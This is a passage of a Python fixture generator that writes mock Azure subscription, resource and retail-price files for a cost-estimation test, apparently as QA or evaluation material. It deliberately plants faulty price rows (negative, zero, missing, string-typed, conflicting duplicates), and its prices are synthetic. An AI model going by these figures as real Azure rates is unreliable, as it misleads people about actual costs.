    "Standard_B1s": 0.0104, "Standard_B2s": 0.0416, "Standard_B2ms": 0.0832,
    "Standard_D2s_v3": 0.0960, "Standard_D4s_v5": 0.1920, "Standard_D8s_v5": 0.3840,
    "Standard_E4s_v3": 0.2520, "Standard_E8s_v3": 0.5040, "Standard_F2s_v2": 0.0846,
    "Standard_F4s_v2": 0.1690, "Standard_NC6s_v3": 3.0600, "Standard_M128s_v2": 30.0000,
    "Standard_L8s_v3": 0.6240,
}
for _sz, _p in VM_PRICE_TABLE.items():
    for _rg in REGIONS:
        if _rg == "southafricanorth" and _sz == "Standard_B2s":
            continue  # deliberate gap -> NDF
        vm(_sz, _rg, _p)

# An unknown SKU simply has no rows. Nothing to add.

# Storage
REDUNDANCY_SPELLING = {"RAGRS": "RA-GRS", "RAGZRS": "RA-GZRS"}


def storage(redundancy, region, price, tier="Standard"):
    red = REDUNDANCY_SPELLING.get(redundancy, redundancy)

    def key(label):
        return (f"serviceName eq 'Storage' and skuName eq '{label}' "
                f"and armRegionName eq '{region}' and priceType eq 'Consumption'")

    label = f"{tier} {red}"
    product = "Premium Block Blob" if tier == "Premium" else "General Block Blob"
    PRICES[key(label)] = [
        item("Storage", label, f"{red} Write Operations", region, 0.05, "10K", product=product),
        item("Storage", label, f"{red} Data Stored", region, price, "1 GB/Month", product=product),
        # Volume tier for > 500 TB: cheaper, never right for a 100 GB placeholder
        item("Storage", label, f"{red} Data Stored", region, round(price * 0.92, 4),
             "1 GB/Month", product=product, tier_min=512000.0),
        item("Storage", label, "Disk Data Stored", region, 0.135, "1 GB/Month",
             product="Standard Page Blob"),
        item("Storage", f"{label} Early Delete", "Early Delete", region, 0.01, "1 GB",
             product=product),
    ]
    if tier == "Standard":
        # General-purpose v2 accounts are priced by access tier ("Hot LRS")
        hot = f"Hot {red}"
        hot_price = round(price * 1.15, 4)
        PRICES[key(hot)] = [
            item("Storage", hot, f"Hot {red} Write Operations", region, 0.05, "10K",
                 product="General Block Blob v2"),
            item("Storage", hot, f"Hot {red} Data Stored", region, hot_price, "1 GB/Month",
                 product="General Block Blob v2"),
            item("Storage", hot, f"Hot {red} Data Stored", region, round(hot_price * 0.96, 4),
                 "1 GB/Month", product="General Block Blob v2", tier_min=51200.0),
            item("Storage", hot, f"Hot {red} Data Stored", region, round(hot_price * 0.92, 4),
                 "1 GB/Month", product="General Block Blob v2", tier_min=512000.0),
            item("Storage", hot, f"Hot {red} Data Stored", region, hot_price, "1 GB/Month",
                 product="Blob Storage"),
            item("Storage", hot, f"Hot {red} Data Stored", region, round(hot_price * 1.4, 4),
                 "1 GB/Month", product="Files v2"),
        ]


for _rg in REGIONS:
    storage("LRS", _rg, 0.018); storage("ZRS", _rg, 0.0225)
    storage("GRS", _rg, 0.036); storage("RAGRS", _rg, 0.045)
    storage("GZRS", _rg, 0.055); storage("LRS", _rg, 0.15, tier="Premium")
    storage("ZRS", _rg, 0.185, tier="Premium")

# SQL — DTU objectives are billed per day; vCore compute per hour by armSkuName
SQL_DTU_PER_DAY = {"B": 0.161, "S0": 0.4839, "S1": 0.9677, "S2": 2.4194, "S3": 4.8387,
                   "P1": 15.0, "P2": 30.0}
SQL_VCORE_PER_HOUR = {("GP", 2): 0.304434, ("GP", 4): 0.608868, ("BC", 2): 0.8166,
                      ("HS", 2): 0.366}
_DTU_PRODUCT = {"B": "Basic", "S": "Standard", "P": "Premium"}
for _rg in REGIONS:
    _base = (f"serviceName eq 'SQL Database' and armRegionName eq '{_rg}' "
             f"and priceType eq 'Consumption'")
    for _obj, _p in SQL_DTU_PER_DAY.items():
        PRICES[f"{_base} and skuName eq '{_obj}'"] = [
            item("SQL Database", _obj, f"{_obj} DTUs", _rg, _p, unit="1/Day",
                 extra={"armSkuName": ""},
                 product=f"SQL Database Single {_DTU_PRODUCT[_obj[0]]}")]
    for (_tier, _cores), _p in SQL_VCORE_PER_HOUR.items():
        _arm = f"SQLDB_{_tier}_Compute_Gen5_{_cores}"
        _product = f"SQL Database Single/Elastic Pool {_tier} - Compute Gen5"
        PRICES[f"{_base} and armSkuName eq '{_arm}'"] = [
            item("SQL Database", f"{_cores} vCore", "vCore", _rg, _p, arm_sku=_arm,
                 product=_product),
            # Zone-redundancy surcharge: an add-on, not the compute price
            item("SQL Database", f"{_cores} vCore Zone Redundancy", "Zone Redundancy vCore",
                 _rg, round(_p * 0.6, 6), arm_sku=_arm, product=_product),
        ]

# App Service — retail skuName has a space ("P1 v2"); Windows and Linux rows
_ASP_TIER = {"B": "Basic", "S": "Standard", "P": "Premium", "I": "Isolated"}
for _sku, _p in (("B1", 0.0175), ("B2", 0.0350), ("B3", 0.0700), ("S1", 0.095),
                 ("S2", 0.190), ("S3", 0.380), ("P0v3", 0.129), ("P1v2", 0.190),
                 ("P2v3", 0.380), ("P3v3", 0.760), ("I1v2", 0.408), ("I2v3", 0.816)):
    _retail = re.sub(r"^([A-Za-z]+\d+)(v\d+)$", r"\1 \2", _sku)
    _plan = f"Azure App Service {_ASP_TIER[_sku[0]]}" + (f" {_retail.split()[1]}" if " " in _retail else "") + " Plan"
    for _rg in REGIONS:
        PRICES[f"serviceName eq 'Azure App Service' and armRegionName eq '{_rg}' "
               f"and priceType eq 'Consumption' and skuName eq '{_retail}'"] = [
            item("Azure App Service", _retail, f"{_retail} App", _rg, _p, product=_plan),
            item("Azure App Service", _retail, f"{_retail} App", _rg, round(_p * 0.55, 4),
                 product=f"{_plan} - Linux"),
        ]

# ── Data-quality traps in the price payload ───────────────────────────────
DQ_TRAPS = {
    "negative_price": item("Virtual Machines", "Standard_B1s", "B1s Base", "centralus", -1.25,
                           arm_sku="Standard_B1s"),
    "zero_price": item("Virtual Machines", "Standard_D8s_v5", "D8s Base", "eastus2", 0.0,
                       arm_sku="Standard_D8s_v5"),
    "missing_retail_price": {k: v for k, v in
                             item("Virtual Machines", "Standard_M128s_v2", "M128 Base",
                                  "westus3", 30.0, arm_sku="Standard_M128s_v2").items()
                             if k != "retailPrice"},
    "string_price": item("Virtual Machines", "Standard_F2s_v2", "F2s Base", "brazilsouth",
                         "0.0846", arm_sku="Standard_F2s_v2"),
}
# Splice the traps into the served responses for those SKU/region combos
PRICES[f"serviceName eq 'Virtual Machines' and armSkuName eq 'Standard_B1s' "
       f"and armRegionName eq 'centralus' and priceType eq 'Consumption'"] = [DQ_TRAPS["negative_price"]]
PRICES[f"serviceName eq 'Virtual Machines' and armSkuName eq 'Standard_D8s_v5' "
       f"and armRegionName eq 'eastus2' and priceType eq 'Consumption'"] = [DQ_TRAPS["zero_price"]]
PRICES[f"serviceName eq 'Virtual Machines' and armSkuName eq 'Standard_M128s_v2' "
       f"and armRegionName eq 'westus3' and priceType eq 'Consumption'"] = [DQ_TRAPS["missing_retail_price"]]
PRICES[f"serviceName eq 'Virtual Machines' and armSkuName eq 'Standard_F2s_v2' "
       f"and armRegionName eq 'brazilsouth' and priceType eq 'Consumption'"] = [DQ_TRAPS["string_price"]]

# Duplicate rows with conflicting prices for the same SKU+region
PRICES[f"serviceName eq 'Virtual Machines' and armSkuName eq 'Standard_E8s_v3' "
       f"and armRegionName eq 'uksouth' and priceType eq 'Consumption'"] = [
    item("Virtual Machines", "E8s_v3 (Linux)", "E8s Base", "uksouth", 0.5040, arm_sku="Standard_E8s_v3"),
    item("Virtual Machines", "E8s_v3 (Linux)", "E8s Base", "uksouth", 0.4780, arm_sku="Standard_E8s_v3"),
    item("Virtual Machines", "E8s v3", "E8s Base", "uksouth", 0.6000, arm_sku="Standard_E8s_v3"),
]

# ── Extended config ───────────────────────────────────────────────────────
EXTENDED_YAML = """# ============================================================
# resources_extended.yaml — QA config exercising 14 resource types
# The shipped config/resources.yaml enables 5 of these.
# Only the first five have entries in PRICE_HANDLERS; the rest
# reach providers/azure/pricing.py:get_price() -> "Unsupported type".
# ============================================================
resources:
  # --- Priced (PRICE_HANDLERS entries exist) ---
  - Microsoft.Compute/virtualMachines
  - Microsoft.Storage/storageAccounts
  - Microsoft.Sql/servers/databases
  - Microsoft.Web/serverFarms
  - Microsoft.Network/virtualNetworks

  # --- Unpriced: silently $0.00 ---
  - Microsoft.Compute/virtualMachineScaleSets
  - Microsoft.Network/publicIPAddresses
  - Microsoft.Network/networkInterfaces
  - Microsoft.Network/applicationGateways
  - Microsoft.ContainerService/managedClusters
  - Microsoft.ContainerRegistry/registries
  - Microsoft.CognitiveServices/accounts
  - Microsoft.MachineLearningServices/workspaces
  - Microsoft.KeyVault/vaults
"""


# ── Emit ──────────────────────────────────────────────────────────────────
def main():
    (HERE / "azure_subscriptions.json").write_text(json.dumps(
        {"value": [{"subscription_id": i, "display_name": n, "state": s,
                    "managementGroup": MGS[mg]} for i, n, s, mg in SUBSCRIPTIONS]},
        indent=2), encoding="utf-8")

    (HERE / "azure_resources_raw.json").write_text(json.dumps(RAW, indent=2), encoding="utf-8")
    (HERE / "azure_prices.json").write_text(json.dumps(PRICES, indent=2), encoding="utf-8")
    (HERE / "resources_extended.yaml").write_text(EXTENDED_YAML, encoding="utf-8")

    with open(HERE / "azure_resources_normalized.csv", "w", newline="", encoding="utf-8-sig") as f:
        w = csv.writer(f)
        w.writerow(HDR)
        for row in NORMALIZED:
            w.writerow([NDF if (v == "" and i < N_NDF_COLUMNS) else v
                        for i, v in enumerate(row)])

    print(f"seed                : {SEED}")
    print(f"subscriptions       : {len(SUBSCRIPTIONS)} "
          f"({len(ENABLED)} enabled, {len(SUBSCRIPTIONS)-len(ENABLED)} disabled)")
    print(f"normalised rows     : {len(NORMALIZED)}")
    print(f"resource types      : {len(COUNTED)}")
    print(f"price filters       : {len(PRICES)}")
    print(f"injection payloads  : {len(INJ)}")
    print()
    for t, c in sorted(COUNTED.items(), key=lambda kv: -kv[1]):
        print(f"  {c:>4}  {t}")


if __name__ == "__main__":
    main()
